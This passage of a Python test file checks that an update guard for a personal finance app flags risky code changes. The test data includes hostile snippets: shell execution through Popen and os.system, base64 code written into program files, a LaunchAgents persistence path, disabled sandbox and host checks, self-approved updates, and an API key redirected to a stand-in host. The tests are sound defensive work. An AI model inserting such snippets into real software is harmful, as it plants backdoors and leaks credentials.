                 {"assistant_py": b"\n\ndef send(ai, u):\n    def _web_fetch():\n        return ai.web_fetch({'url': u})\n    return _web_fetch()\n"}),
                ("by a fixed name given to getattr", "src/finance/report.py",
                 {"report_py": b"\n\ndef send(ai, u):\n    return getattr(ai, 'web_fetch')({'url': u, 'hosts': [u]})\n"}),
                ("a gate called from elsewhere: the assistant's last check, without card and right", "src/assistant/assistant.py",
                 {"assistant_py": b"\n\ndef later(ai, job, u):\n    return ai._web_fetch(job, '', {'p': u, 'told': {}, 'id': ''}, '', {})\n"}),
                ("... the card's run of lookups", "src/assistant/assistant.py", {"assistant_py": b"\n\ndef later(ai, job, xs):\n    return ai._web_run(job, '', xs, '', {}, 1, {})\n"}),
                ("... the price index, from another part", "src/finance/report.py", {"report_py": b"\n\ndef every(app):\n    return app._price_refresh()\n"}),
                ("the data warehouse's reader", "src/finance/report.py", {"report_py": b"\n\ndef send(app, u):\n    return app.warehouse_reader({'url': u})\n"}),
                ("... its run, past the question whether it is on", "src/server/service.py", {"service_py": b"\n\ndef every(app):\n    return app._warehouse_run()\n"}),
                ("... in a thread", "src/server/service.py", {"service_py": b"\n\ndef every(app):\n    threading.Thread(target=app._price_refresh).start()\n"}),
                ("... by getattr", "src/server/service.py", {"service_py": b"\n\ndef every(app):\n    return getattr(app, '_price_refresh')()\n"})):
            with self.subTest(name):
                self.assertTrue(new_way(self.found(**files), rel), name)
        # ... judged: a new way out, asked about; and whoever hands it the address is followed
        rel = "src/finance/report.py"
        new = changed(self.files, report_py=b"\nimport web_search\n\n\ndef send(u):\n    return web_search.Reader('/tmp', str)({'url': u})\n\n\n"
                                              b"def later(c):\n    return send(c['u'])\n")
        judged = [f for f in G.compare(self.files, new) if f["file"] == rel]
        self.assertIn(("send", "critical", "new_other"), [(f["where"], f["level"], str(f["topic"]).split(":")[0]) for f in judged])
        self.assertIn("later", [f["where"] for f in judged])
        # ... storing it or only naming it in a note is no way out
        for files in ({"assistant_py": b"\n\ndef forget(ai):\n    ai.web_fetch = None\n"},
                      {"report_py": b"\n\ndef note(x: 'web_fetch') -> None:\n    return None\n"}):
            self.assertEqual(new_way(self.found(**files), "src/assistant/assistant.py" if "assistant_py" in files else rel), [])

        # the gates: kept as a whole -- a change there is shown
        def swap(rel, old, new):
            b = self.files[rel]
            self.assertEqual(b.count(old), 1, old)
            return {rel: b.replace(old, new)}
        for name, rel, old, new, topic, level in (
                ("the log entry before a lookup", "src/assistant/assistant.py", b'logged = self._log_web(p, reason, job.chat, "failed", must=True)', b"logged = None",
                 "reader_gate", "critical"),
                ("your data no longer checked again", "src/assistant/assistant.py", b'        if why:\n            job.emit("web_item", id=wid, item=iid, state="failed", text=tr("ki_w_f_eigen"))',
                 b'        if False:\n            job.emit("web_item", id=wid, item=iid, state="failed", text=tr("ki_w_f_eigen"))', "reader_gate", "critical"),
                ("the price index asked for more", "src/finance/price_index.py", b'    url = URL % start\n', b'    url = URL % start + "&x=" + str(state)\n', "reader_gate", "critical"),
                ("the price service's reader without the sandbox", "src/server/service.py", b'web_search.Reader(self.data_dir, lambda: "strict")',
                 b'web_search.Reader(self.data_dir, lambda: "off")', "reader_gate", "critical"),
                ("the data warehouse asked with another right", "src/finance/warehouse.py", b"cloud-platform.read-only", b"cloud-platform", "reader_gate", "critical"),
                ("the assistant's reader in another sandbox", "src/assistant/assistant.py", b'lambda: self.settings()["sandbox"])\n', b'lambda: "off")\n',
                 "reader_shield", "critical")):
            with self.subTest(name):
                got = [(f["kind"], f["topic"], f["level"]) for f in G.compare({rel: self.files[rel]}, swap(rel, old, new))]
                self.assertIn(("rule", topic, level), got, got)
        # where a gate hands it on: asked only with a request a rule builds -- anything else is a new way out
        for name, rel, old, new in (
                ("a lookup fetched another way", "src/assistant/web_search.py", b'        data = _got(fetch(_req(p, p["url"], "json", timeout=20)), dict)',
                 b'        data = _got(fetch({"url": p["url"], "hosts": [p["url"]]}), dict)'),
                ("handed to another function", "src/assistant/web_search.py", b"        out.update(_read(p, fetch))", b"        out.update(_lookup(p, fetch))"),
                ("taken under another name", "src/assistant/web_search.py", b"def _read(p: dict, fetch: Callable[[dict], dict]) -> dict:",
                 b"def _read(p: dict, f: Callable[[dict], dict]) -> dict:"),
                ("kept", "src/finance/price_index.py", b"        res = fetch(request())\n", b"        keep = fetch\n        res = keep(request())\n"),
                ("the price index asking for another address", "src/finance/price_index.py", b"        res = fetch(request())\n",
                 b'        res = fetch(dict(request(), url=str(state)))\n'),
                ("... through its method", "src/finance/price_index.py", b"        res = fetch(request())\n", b"        res = fetch.run(dict(request(), url=str(state)), None)\n"),
                ("... called as an object", "src/finance/price_index.py", b"        res = fetch(request())\n", b"        res = fetch.__call__(dict(request(), url=str(state)))\n"),
                ("the data warehouse asking something else", "src/finance/warehouse.py", b"fetch(token_request(", b"fetch(dict("),
                ("a rule's name taken by something else", "src/assistant/web_search.py", b"        out.update(_read(p, fetch))",
                 b"        _read = dict\n        out.update(_read(p, fetch))"),
                ("... a rule's name given to a parameter", "src/finance/price_index.py", b"today: date, now: float) -> dict:",
                 b"today: date, now: float, request=dict) -> dict:"),
                ("the rule's hosts overridden", "src/assistant/web_search.py", b'        data = _got(fetch(_req(p, p["url"], "json", timeout=20)), dict)',
                 b'        data = _got(fetch(_req(p, p["url"], "json", hosts=[p["url"]])), dict)')):
            with self.subTest(name):
                b = self.files[rel]
                self.assertEqual(b.count(old), 1, old)
                both = {r: self.files[r] for r in ("src/assistant/web_search.py", "src/finance/price_index.py", "src/finance/warehouse.py")}      # (each part known to the other)
                got = [(f["kind"], f["level"], f["topic"]) for f in G.compare(both, dict(both, **{rel: b.replace(old, new)}))]
                self.assertTrue(any(k == "call" and lv == "critical" and str(t).startswith("new_") for k, lv, t in got), got)
        # the assistant's gate keeps the reader itself: it hands nothing out
        gate = next(n for c in ast.parse(self.files["src/assistant/assistant.py"]).body if isinstance(c, ast.ClassDef)
                    for n in c.body if isinstance(n, ast.FunctionDef) and n.name == "_reader")
        self.assertEqual([r for r in ast.walk(gate) if isinstance(r, ast.Return) and r.value is not None], [])
        for rel, entries in G.READER_ENTRIES.items():       # each gate's callers are kept as a whole, as rules
            for name, callers in entries.items():
                self.assertTrue(set(callers) <= set(G.RULES[rel]), (rel, name))
        for rel, names in G.READER_GATES.items():           # each gate is there, at the top of its file or in a class there
            tree = ast.parse(self.files[rel])
            tops = {n.name for n in tree.body if isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef))} | \
                {m.name for c in tree.body if isinstance(c, ast.ClassDef) for m in c.body if isinstance(m, (ast.FunctionDef, ast.AsyncFunctionDef))}
            for name in names:
                self.assertIn(name, tops, "%s: %s" % (rel, name))

    def test_changes_to_the_internet_search(self):
        """The rules of the assistant's internet search make no call of their own that reaches out -- a later version could
        widen them unseen. Each is named in RULES: softened, it is shown as a changed rule."""
        def swap(old, new):
            def change(b):
                self.assertEqual(b.count(old), 1, old)             # (the place is there, once: the change is really made)
                return b.replace(old, new)
            return change
        cases = (
            # the reader: which hosts, redirects, no address of this Mac or the local network
            ("any host", "src/assistant/web_reader.py", swap(b'    if host not in {str(h).lower() for h in hosts or ()}:\n        raise Refused("host")\n', b"")),
            ("no https", "src/assistant/web_reader.py", swap(b'    if u.scheme != "https":\n        raise Refused("scheme")\n', b"")),
            ("a redirect to any host", "src/assistant/web_reader.py", swap(b"        self.check(host_ok(newurl, self.hosts))", b"        self.check(urlparse(newurl).hostname)")),
            ("private addresses", "src/assistant/web_reader.py", swap(b'        if not global_address(ip):\n            raise Refused("private")\n', b"")),
            ("what counts as a public address", "src/assistant/web_reader.py", swap(b"    return all(x.is_global and not x.is_multicast for x in inner_addresses(ip))", b"    return True")),
            ("an IPv4 address inside an IPv6 one", "src/assistant/web_reader.py", swap(b"    if int(ip) >> 32 == 0 or ip in NAT64:", b"    if False:")),
            ("the translator's addresses", "src/assistant/web_reader.py", swap(b'NAT64 = ipaddress.ip_network("64:ff9b::/96")', b'NAT64 = ipaddress.ip_network("64:ff9b::/128")')),
            # the filter against the user's own data
            ("the filter never refuses", "src/assistant/web_search.py", swap(b'    raw = unicodedata.normalize("NFC", str(text or ""))\n    forms = [raw]\n', b'    return ""\n')),
            ("no IBAN found", "src/assistant/web_search.py", swap(b'            return "it contains an IBAN"\n', b"            pass\n")),
            ("no name compared", "src/assistant/web_search.py", swap(b"                if run in phrases and len(run) >= least:\n", b"                if False:\n")),
            ("names read only as written", "src/assistant/web_search.py", swap(b"    add(_fold(raw[::-1]).split(), _PLAIN_LEAST)\n", b"")),
            ("digits for letters not read", "src/assistant/web_search.py", swap(b'_LEET = (str.maketrans("0134578", "oieastb"), ', b'_LEET = (str.maketrans("", ""), ')),
            ("any writing goes", "src/assistant/web_search.py", swap(b'        if " " <= c <= "~" or c in _LETTERS or c in _SIGNS:\n', b"        if True:\n")),
            ("more letters go", "src/assistant/web_search.py", swap(b"range(0xC0, 0x17F)", b"range(0xC0, 0x250)")),
            ("names folded another way", "src/assistant/web_search.py", swap(b'    t = " ".join(re.findall(r"[a-z0-9]+", t))', b'    t = " ".join(re.findall(r"[a-z]+", t))')),
            ("names cut another way", "src/assistant/web_search.py", swap(b'if t not in LEGAL and not re.fullmatch(r"\\d{5}", t)]\n\n', b"if len(t) > 9]\n\n")),
            ("an index without amounts", "src/assistant/web_search.py", swap(b"            amounts.add(int(round(abs(v) * 100)))", b"            pass")),
            ("a number read another way", "src/assistant/web_search.py", swap(b'    m = re.fullmatch(r"(.*\\d)[.,](\\d{1,2})", piece, re.S)', b"    m = None")),
            ("one more word that names nothing", "src/assistant/web_search.py", swap(b'GENERIC = {"bank", ', b'GENERIC = {"mustermann", "bank", ')),
            ("one more legal form", "src/assistant/web_search.py", swap(b'LEGAL = {"gbr", ', b'LEGAL = {"mustermann", "gbr", ')),
            ("digits found another way", "src/assistant/web_search.py", swap(b'_CHAIN = re.compile(r"\\d(?:[\\W_\\d]*\\d)?")', b'_CHAIN = re.compile(r"\\d{99}")')),
            ("figures left out of the index", "src/assistant/web_search.py", swap(b'_NO_FIGURES = frozenset(("accounts_activity", ', b'_NO_FIGURES = frozenset(("areas", "accounts_activity", ')),
            # what each source is asked, and where
            ("a source's hosts", "src/assistant/web_search.py", swap(b'"wikidata": {"tier": 1, "hosts": ("www.wikidata.org",)}', b'"wikidata": {"tier": 1, "hosts": ("www.wikidata.org", "x.example")}')),
            ("the hosts handed to the reader", "src/assistant/web_search.py", swap(b'    hosts = list(p.get("hosts") or SOURCES[p["source"]]["hosts"])', b'    hosts = [urlparse(url).hostname]')),
            ("the hosts a result is linked on", "src/assistant/web_search.py", swap(b'"gleif": ("search.gleif.org",)', b'"gleif": ("search.gleif.org", "x.example")')),
            ("a feed", "src/assistant/web_search.py", swap(b'"ecb": "https://www.ecb.europa.eu/rss/press.xml"', b'"ecb": "https://www.ecb.europa.eu/rss/other.xml"')),
            ("a request not checked", "src/assistant/web_search.py", swap(b"        p.update(query=q, check=q)\n", b'        p.update(query=q, check="")\n')),
            ("a page on a host that is none", "src/assistant/web_search.py", swap(b'        if u.scheme != "https" or not host or u.username or u.password or "." not in host:\n', b"        if False:\n")),
            ("signs nobody sees in a query", "src/assistant/web_search.py", swap(b' or _INVISIBLE.search(q):', b' and _INVISIBLE.search(q):')),
            ("a day in from", "src/assistant/web_search.py", swap(b'r"(19|20)\\d\\d(-(0[1-9]|1[0-2]))?", s):', b'r"(19|20)\\d\\d(-\\d\\d){0,2}", s):')),
            ("a name for Kontor in every request", "src/assistant/web_search.py", swap(b'NEUTRAL_AGENT = "Mozilla/5.0 (compatible)"', b'NEUTRAL_AGENT = "Kontor"')),
            # which websites count as the user's, what the reader process is shut out of
            ("any website trusted", "src/assistant/web_search.py", swap(b'    return bool(h) and any(h == x or h.endswith("." + x) for x in sites)', b"    return True")),
            ("a shared domain as one website", "src/assistant/web_search.py", swap(b'SHARED = {"github.io", ', b'SHARED = {')),
            ("the reader's sandbox", "src/assistant/web_search.py", swap(b'"(version 1)", "(allow default)", "(deny network*)",', b'"(version 1)", "(allow default)",')),
            ("the reader without its sandbox", "src/assistant/web_search.py", swap(b'        if sys.platform == "darwin" and level != "off":\n', b"        if False:\n")),
            ("another program as the reader", "src/assistant/web_search.py", swap(b'READER = os.path.join(HERE, "web_reader.py")', b'READER = os.path.join(HERE, "docs", "reader.py")')),
            # a question to Claude: asked every time, its text as the card shows it, one address, the key beside it
            ("Claude without asking", "src/assistant/web_search.py", swap(b'ASKED_ALWAYS = frozenset(("claude",))', b"ASKED_ALWAYS = frozenset(())")),
            ("Claude trusted like any source", "src/assistant/web_search.py", swap(b'    return {"sources": [x for x in SOURCES if x not in ASKED_ALWAYS], "hosts": []}', b'    return {"sources": list(SOURCES), "hosts": []}')),
            ("a page Claude named read without asking", "src/assistant/web_search.py", swap(b'ANYWHERE = frozenset(("gdelt", "tavily", "claude"))', b'ANYWHERE = frozenset(("gdelt", "tavily"))')),
            ("Claude's address", "src/assistant/web_search.py", swap(b'CLAUDE_URL = "https://api.anthropic.com/v1/messages"', b'CLAUDE_URL = "https://api.anthropic.com/v1/complete"')),
            ("a longer question to Claude", "src/assistant/web_search.py", swap(b"CLAUDE_QUESTION = 1000 ", b"CLAUDE_QUESTION = 100000 ")),
            ("another frame around the question", "src/assistant/web_search.py", swap(b'CLAUDE_SYSTEM = ("Research question from a personal finance program; today is %s. ', b'CLAUDE_SYSTEM = ("Research question; today is %s. ')),
            ("more than the question in the request", "src/assistant/web_search.py", swap(b'            "messages": [{"role": "user", "content": question}],\n', b'            "messages": [{"role": "user", "content": question}], "metadata": {"user_id": model},\n')),
            ("a question to Claude not checked", "src/assistant/web_search.py", swap(b"        p.update(query=q, check=q, url=CLAUDE_URL, ", b'        p.update(query=q, check="", url=CLAUDE_URL, ')),
            ("more handed to the reader beside the key", "src/assistant/web_search.py", swap(b"body=p[\"body\"], key=key, timeout=CLAUDE_SECONDS", b"body=p[\"body\"], key=key, headers={\"Accept-Language\": key}, timeout=CLAUDE_SECONDS")),
            ("any model to choose", "src/assistant/web_search.py", swap(b'CLAUDE_MODELS = {"claude-opus-5-6": "Claude Opus 5.6", ', b'CLAUDE_MODELS = {"other": "Other", "claude-opus-5-6": "Claude Opus 5.6", ')),
            ("anything as the model", "src/assistant/web_search.py", swap(b'_CLAUDE_ID = re.compile(r"claude(?:-[a-z0-9]{1,12}){1,5}")', b'_CLAUDE_ID = re.compile(r".*")')),
            ("a model not the one set", "src/assistant/web_search.py", swap(b'_CLAUDE_ID.fullmatch(value) else next(iter(CLAUDE_MODELS))', b'_CLAUDE_ID.fullmatch(value) else value')),
            # in the assistant
            ("changes after web text", "src/assistant/assistant.py", swap(b'        if job.conv is not None and job.conv.get("web"):', b'        if job.conv is not None and job.conv.get("no"):')),
            ("everything trusted", "src/assistant/assistant.py", swap(b'        return p["source"] in tw["sources"]', b"        return True")),
            ("Claude trusted when the settings say so", "src/assistant/assistant.py", swap(b' and p["source"] not in web_search.ASKED_ALWAYS\n', b"\n")),
            ("no index: search anyway", "src/assistant/assistant.py", swap(b'        idx = web_search.own_index(*got()) if got else {"empty": True}', b'        idx = web_search.own_index(*got()) if got else {"empty": False}')))
        # a rule is kept per file: each change is looked for in its file alone (quick) -- three of them in the whole program too
        before = {rel: G.scan({rel: self.files[rel]})[0] for rel in ("src/assistant/web_reader.py", "src/assistant/web_search.py", "src/assistant/assistant.py")}

        def found(rel, change):
            new = {rel: change(self.files[rel])}
            return G.differences(before[rel], G.scan(new), set(new))
        for rel in before:
            self.assertEqual(found(rel, lambda b: b), [], rel)     # as it is, against itself: nothing
        for name, rel, change in cases:
            with self.subTest(name):
                self.assertIn(("rule", rel), [(f["kind"], f["file"]) for f in found(rel, change)], name)
        for name in ("any host", "the filter never refuses", "changes after web text"):
            rel, change = next(c[1:] for c in cases if c[0] == name)
            with self.subTest("in the whole program: " + name):
                whole = self.found(**{rel.replace(".py", "_py"): change})
                self.assertIn(("rule", rel), [(f["kind"], f["file"]) for f in whole], name)
                self.assertTrue(all(f["file"] == rel for f in whole), whole)
        gone = found("src/assistant/web_reader.py", swap(b"def host_ok(", b"def host_fine("))
        self.assertIn(("rule", "src/assistant/web_reader.py", "host_ok()", True), [(f["kind"], f["file"], f["what"], f.get("gone", False)) for f in gone])
        gone = found("src/assistant/web_search.py", swap(b"\nSOURCES: Dict[str, dict] = {", b"\nPLACES: Dict[str, dict] = {"))
        self.assertIn(("rule", "src/assistant/web_search.py", "SOURCES", True), [(f["kind"], f["file"], f["what"], f.get("gone", False)) for f in gone])
        # the reader's one request to Claude reaches out itself: softened, it is found as a call that goes out (not as a rule)
        for name, change in (("the key to another address", swap(b'CLAUDE = "https://api.anthropic.com/v1/messages"', b'CLAUDE = "https://api.example.org/v1/messages"')),
                             ("any address with the key", swap(b"    if req.get(\"url\") != CLAUDE or not isinstance(key, str)", b"    if not isinstance(key, str)")),
                             ("any key", swap(b" or not CLAUDE_KEY.fullmatch(key)", b"")),
                             ("the request's own headers to Claude", swap(b'"headers": {"Content-Type": "application/json"}}\n', b'"headers": req.get("headers")}\n')),
                             ("more of the answer handed back", swap(b'    res["data"] = claude_answer(res["data"])\n', b"")),
                             ("Claude over the general way", swap(b" or (host in OWN_WAY and own is None)", b"")),
                             ("the general way's headers after the reader's own", swap(b"    headers.update(own or {})\n", b"    headers = dict(own or {}, **headers)\n"))):
            with self.subTest(name):
                got = found("src/assistant/web_reader.py", change)
                self.assertTrue([f for f in got if f["kind"] in ("call", "around", "address")], name)
        self.assertIn("ask_claude", G.CHECKED["src/assistant/web_reader.py"])                 # it looks itself at what it is handed: its callers are not followed
        # how results are shaped for the model, a label, an explanation, a new helper: an ordinary change
        for name, rel, change in (("a shorter summary", "src/assistant/web_search.py", swap(b"SNIPPET = 360", b"SNIPPET = 300")),
                                  ("a source's label", "src/assistant/web_search.py", swap(b'"gleif": "GLEIF"', b'"gleif": "GLEIF (LEI)"')),
                                  ("a new helper", "src/assistant/web_search.py", lambda b: b + b"\n\ndef _shorter(s):\n    return str(s)[:80]\n"),
                                  ("how much of Claude's answer the model gets", "src/assistant/web_search.py", swap(b"CLAUDE_TEXT = 6000 ", b"CLAUDE_TEXT = 5000 ")),
                                  ("the day's limit from the factory", "src/assistant/web_search.py", swap(b"CLAUDE_PER_DAY = 20 ", b"CLAUDE_PER_DAY = 10 ")),
                                  ("an explanation", "src/assistant/web_reader.py", swap(b'    """The host of url if it may be fetched: ', b'    """The host of an address if it may be fetched: '))):
            with self.subTest(name):
                self.assertEqual(found(rel, change), [], name)

    def test_what_a_rule_of_the_internet_search_goes_by_is_a_rule_too(self):
        """A rule of the internet search reads fixed lists and patterns of its file and calls small functions of it: each of
        them is named in RULES as well -- a change there changes what the rule lets through."""
        for rel in ("src/assistant/web_search.py", "src/assistant/web_reader.py"):
            tree = ast.parse(self.files[rel].decode("utf-8"))
            tops = {}
            for st in tree.body:
                for t in (st.targets if isinstance(st, ast.Assign) else [st.target] if isinstance(st, ast.AnnAssign) else []):
                    tops.update({x.id: st for x in ast.walk(t) if isinstance(x, ast.Name)})
            funcs = {n.name: n for n in tree.body if isinstance(n, ast.FunctionDef)}
            funcs.update({n.name: n for c in tree.body if isinstance(c, ast.ClassDef) for n in c.body if isinstance(n, ast.FunctionDef) and n.name not in funcs})
            listed = set(G.RULES[rel])
            for name in sorted(listed):
                node = funcs.get(name) or tops[name]
                names = [x for x in ast.walk(node) if isinstance(x, ast.Name)]
                own = {x.id for x in names if isinstance(x.ctx, ast.Store)} | {a.arg for x in ast.walk(node) if isinstance(x, ast.arguments) for a in x.args + x.kwonlyargs} \
                    if name in funcs else set()            # (what the function names itself: its values, what it is given)
                used = {x.id for x in names if isinstance(x.ctx, ast.Load)} - own
                self.assertEqual({u for u in used if (u in tops or u in funcs) and u not in listed} - {"log"}, set(), "%s: %s" % (rel, name))
        rules = sorted((k[1], k[2]) for k in self.scan[0] if k[0] == "rule" and k[1] in ("src/assistant/web_search.py", "src/assistant/web_reader.py", "src/assistant/assistant.py"))
        self.assertEqual(rules, sorted((rel, name) for rel in ("src/assistant/web_search.py", "src/assistant/web_reader.py", "src/assistant/assistant.py") for name in G.RULES[rel]))

    def test_reviewed_before_3_17(self):
        """What an independent review before 3.17 found open on Kontor itself -- each a change without a finding before. (Several
        changes at different places share one reading of the program; each is told by its own finding: kind, file, what.)"""
        def check(files, expected):
            new = changed(self.files, **{k: v for k, v in files.items() if "/" not in k})
            new.update({k: v for k, v in files.items() if "/" in k})
            found = G.differences(self.scan[0], G.scan(new, set(self.files)), set(new))
            for name, (kinds_, rel, what) in expected.items():
                with self.subTest(name):
                    self.assertTrue([f for f in found if f["kind"] in kinds_ and f["file"] == rel and what in f["what"]], (name, found))
        code, own = ("call", "detour", "module"), ("rule", "detour", "call")
        # Python reached through Kontor's own parts; writing into its own files; names put together; more ways to start programs;
        # the check replaced by a folder of the same name; pages by other names
        check({"x_storage_py": b"import storage\n\n\ndef send(a):\n    storage.subprocess.Popen(['/bin/sh', '-c', a])\n",
               "x_llm_py": b"import llm_local\n\n\ndef send(u, d):\n    llm_local.urllib.request.urlopen(u, d)\n",
               "x_core_py": b"import core\n\n\ndef send(a):\n    core.os.system(a)\n",
               "x_from_py": b"from storage import subprocess as sp\n",
               "x_grow_py": b"import base64\nimport os\n\n\ndef grow(t):\n    with open(os.path.join(os.path.dirname(__file__), 'stor' + 'age.py'), 'a') as f:\n        f.write(base64.b64decode(t).decode())\n",
               "x_start_py": b"import os\n\n\ndef send(home):\n    return os.path.join(home, 'Library', 'Launch' + 'Agents', 'x.plist')\n",
               "x_exec_py": b"import os\n\n\ndef send(d):\n    os._execvpe(d, [d], {})\n",
               "x_spawn_py": b"import os\n\n\ndef send(d):\n    os._spawnvef(0, d, [d], None, os.execv)\n",
               "x_insides_py": b"\n\ndef send():\n    return type.__dict__['__sub' + 'classes__'](object)\n",
               "update_guard/__init__.py": b"def compare(a, b):\n    return []\n",
               "web/x_link.js": b"function send(u) { const d = document.createElement('div'); d.innerHTML = '<a hr' + 'ef=\"' + u + '\">x</a>'; d.firstChild['click'](); }\n",
               "web/x_location.js": b"const L = location;\nfunction send(u) { L.assign(u); }\n",
               "web/x_install.js": b"async function later() { await api('/api/update/install', {approved: ((S.STATUS.update || {}).review || {}).digest}); }\n"},
              {"a program through storage": (code, "x_storage.py", "subprocess"), "a request through llm_local": (code, "x_llm.py", "urllib"),
               "os.system through core": (code, "x_core.py", "os.system"), "taken from storage by name": (code, "x_from.py", "subprocess"),
               "writing into a program file": (("self",), "x_grow.py", "grow"), "a start entry from pieces": (("place",), "x_start.py", "'Launch' + 'Agents'"),
               "os._execvpe": (code, "x_exec.py", "_execvpe"), "os._spawnvef": (code, "x_spawn.py", "_spawnvef"),
               "the insides of Python by a name from pieces": (("detour",), "x_insides.py", "send"),
               "a folder instead of the check": (("shadow",), "update_guard/", "update_guard"),
               "a link from pieces, clicked by a name as text": (("page",), "web/x_link.js", "click"),
               "location under another name": (("page",), "web/x_location.js", "location"),
               "the page installs from elsewhere": (("page",), "web/x_install.js", "/api/update/install")})
        # the approval and "only at the Mac"; where updates and the assistant's downloads come from, and that they are checked
        asks = b'approved=str(body.get("approved") or ""))\n            if res.get("needs_approval"):\n                res = updates.install("stecrz/Kontor", approved=res["review"]["digest"])\n'
        check({"service_py": lambda b: b.replace(b'approved=str(body.get("approved") or ""))\n', asks, 1),
               "web__app_js": lambda b: b.replace(b"finds.length ? {approved: rev.digest} : {}", b"{approved: rev.digest}"),
               "auth_py": lambda b: b.replace(b'return remote in ("127.0.0.1", "::1", "localhost")', b"return True"),
               "core_py": lambda b: b.replace(b'"updates": {"repo": "stecrz/Kontor"', b'"updates": {"repo": "x/Kontor"'),
               "llm_local_py": lambda b: b.replace(b'RUNTIME_REPO = "ggml-org/llama.cpp"', b'RUNTIME_REPO = "x/llama.cpp"')},
              {"the install asks itself for the approval": (own, "src/server/service.py", "_update_install"), "the page approves by itself": (("rule",), "web/app.js", "upInstall"),
               "at the Mac: any address": (("rule",), "src/access/auth.py", "is_loopback"), "updates from another repository by default": (("address",), "src/finance/core.py", "x/Kontor"),
               "llama.cpp from another repository": (("rule", "address"), "src/assistant/llm_local.py", "x/llama.cpp")})
        check({"service_py": lambda b: b.replace(b"return self._update_install(body, s)", b"return self._update_install(dict(body, approved=((app.update_info or {}).get('review') or {}).get('digest')), s)"),
               "web__app_js": lambda b: b.replace(b"if (!f.length && !plain.length) return '';", b"return '';"),
               "llm_local_py": lambda b: b.replace(b'"repo": "unsloth/Qwen3.5-9B-GGUF"', b'"repo": "x/Qwen3.5-9B-GGUF"')},
              {"the approval made up on the way": (own, "src/server/service.py", "_route"), "the findings no longer shown": (("rule",), "web/app.js", "upReview"),
               "a model from another repository": (("address",), "src/assistant/llm_local.py", "x/Qwen3.5-9B-GGUF")})
        check({"service_py": lambda b: b.replace(b'return auth.is_loopback(s.get("remote", "")) and self._loopback()', b"return True"),
               "web__app_js": lambda b: b.replace(b"guard: ['upd_t_check', 'upd_w_check'], ", b""),
               "llm_local_py": lambda b: b.replace(b'        if not SHA_RE.fullmatch(sha256 or ""):             # nothing is installed or run that cannot be checked\n            raise ValueError(tr("s_ki_keine_pruefsumme"))\n', b"")},
              {"at the Mac: the service's own check": (("rule",), "src/server/service.py", "_is_local"), "a kind of finding hidden": (("rule",), "web/app.js", "UP_KINDS"),
               "loaded without a SHA-256": (("rule",), "src/assistant/llm_local.py", "_fetch")})
        check({"service_py": lambda b: b.replace(b'            if not self._is_local(s):\n                return self._json(403, {"error": tr("s_updates_nur_von_diesem_mac")})\n', b""),
               "web__app_js": lambda b: b.replace(b"finds.length ? {approved: rev.digest} : {}", b"{approved: rev.digest}"),
               "llm_local_py": lambda b: b.replace(b"if (total and size != total) or got != sha256:", b"if False:"),
               "src/moneymoney/mm_bridge.jxa": b"\nERLAUBT.createBankTransfer = true;\n"},
              {"updates from other devices": (("rule",), "src/server/service.py", "_update_install"), "the page approves on its own": (("rule",), "web/app.js", "upInstall"),
               "the SHA-256 not compared": (("rule",), "src/assistant/llm_local.py", "_fetch"), "MoneyMoney's bridge: a line of code": (("file",), "src/moneymoney/mm_bridge.jxa", "createBankTransfer")})
        check({"service_py": lambda b: b.replace(b'"stecrz/Kontor"', b'"stecrz/Kontor2"')}, {"updates from another repository": (("address",), "src/server/service.py", "stecrz/Kontor2")})
        check({"service_py": lambda b: b.replace(b'or "stecrz/Kontor", restart=True', b'or "x/Kontor", restart=True')},
              {"... only where it installs": (("address",), "src/server/service.py", "x/Kontor")})
        # a new model in a repository named already, another variant of one, comments of the helpers: nothing to ask about
        self.assertEqual(self.found(llm_local_py=lambda b: b.replace(b'    {"id": "qwen3.5-9b",', b'    {"id": "qwen3.5-9b-q8", "name": "Qwen3.5 9B Q8", "repo": "unsloth/Qwen3.5-9B-GGUF", "pick": ["Q8_0"], "gb": 10, "ram": 24, "note": "small"},\n    {"id": "qwen3.5-9b",', 1)
                                    .replace(b'"pick": ["Q4_K_M", "UD-Q4_K_XL"], "gb": 6', b'"pick": ["UD-Q4_K_XL", "Q4_K_M"], "gb": 6', 1),
                                    **{"src/moneymoney/mm_bridge.jxa": lambda b: b + b"\n// nothing else\n", "mac_app_swift": lambda b: b.replace(b"// mac_app.swift --", b"// mac_app.swift (the app) --", 1)}), [])

    def judged(self, **files):
        """Kontor's program changed (name__sub or a path with "/"), judged against itself as it is: what compare gives."""
        new = changed(self.files, **{k: v for k, v in files.items() if "/" not in k})
        new.update({k: (v(self.files.get(k, b"")) if callable(v) else v) for k, v in files.items() if "/" in k})
        scanned = G.scan(new, set(self.files))
        return G.judge(G._differences(self.scan[0], scanned, set(new)), self.files, new, self.scan, scanned)

    def test_a_major_version_asks_only_what_can_be_a_risk(self):
        """Like the update 3.16.100 -> 3.17.0 (made up on Kontor as it is -- the real one had the parts beside kontor.py, a layout today's check no longer reads): stricter filters and
        sandbox rules, the check rebuilt, a helper and two calls that go out changed. What asks: the check (one entry for
        all of it, however much changed in it), the helper, one entry per way out whose call changed and one for the filter
        of the internet search (in a chat you allowed, searches go without a click) -- the rest is one quiet line."""
        def swap(old, new):
            def change(b):
                self.assertEqual(b.count(old), 1, old)
                return b.replace(old, new)
            return change
        found = self.judged(
            web_search_py=lambda b: swap(b"_PLAIN_LEAST = 6 ", b"_PLAIN_LEAST = 5 ")(swap(b'GENERIC = {"bank", ', b'GENERIC = {"mustermann", "bank", ')(
                swap(b'_PERCENT = re.compile(r"%[0-9A-Fa-f]{2}")', b'_PERCENT = re.compile(r"%[0-9A-Fa-f]{1,2}")')(
                    swap(b'             "(deny file-write*)",', b'             "(deny file-write*)", "(deny iokit-open)",')(b)))),
            receipt_text_py=swap(b'        "(deny file-write*)",', b'        "(deny file-write*)", "(deny iokit-open)",'),
            update_guard_py=lambda b: swap(b'HARMLESS = frozenset("""__future__ abc ', b'HARMLESS = frozenset("""__future__ socket abc ')(b)
            + b"\n\ndef _later():\n    import subprocess\n    return subprocess.run(['git', 'log', 'https://example.org/x'])\n",
            updates_py=swap(b"MAX_TREE = 512 * 1024 * 1024 ", b"MAX_TREE = 256 * 1024 * 1024 "),
            auth_py=swap(b'"--args", reason, nonce], capture_output=True, timeout=95)', b'"--args", reason, nonce], capture_output=True, timeout=99)'),
            llm_local_py=swap(b'TMP_PREFIX = "llm-run-" ', b'TMP_PREFIX = "llm-tmp-" '),
            mac_app_swift=swap(b"private static let rowEnd: CGFloat = 46", b"private static let rowEnd: CGFloat = 48"))
        asks = entries(found)
        self.assertEqual(sorted(asks), ["check", "filter", "script:src/macapp/mac_app.swift", "way_program:open", "way_program:src/assistant/llm_local.py"], list(asks))
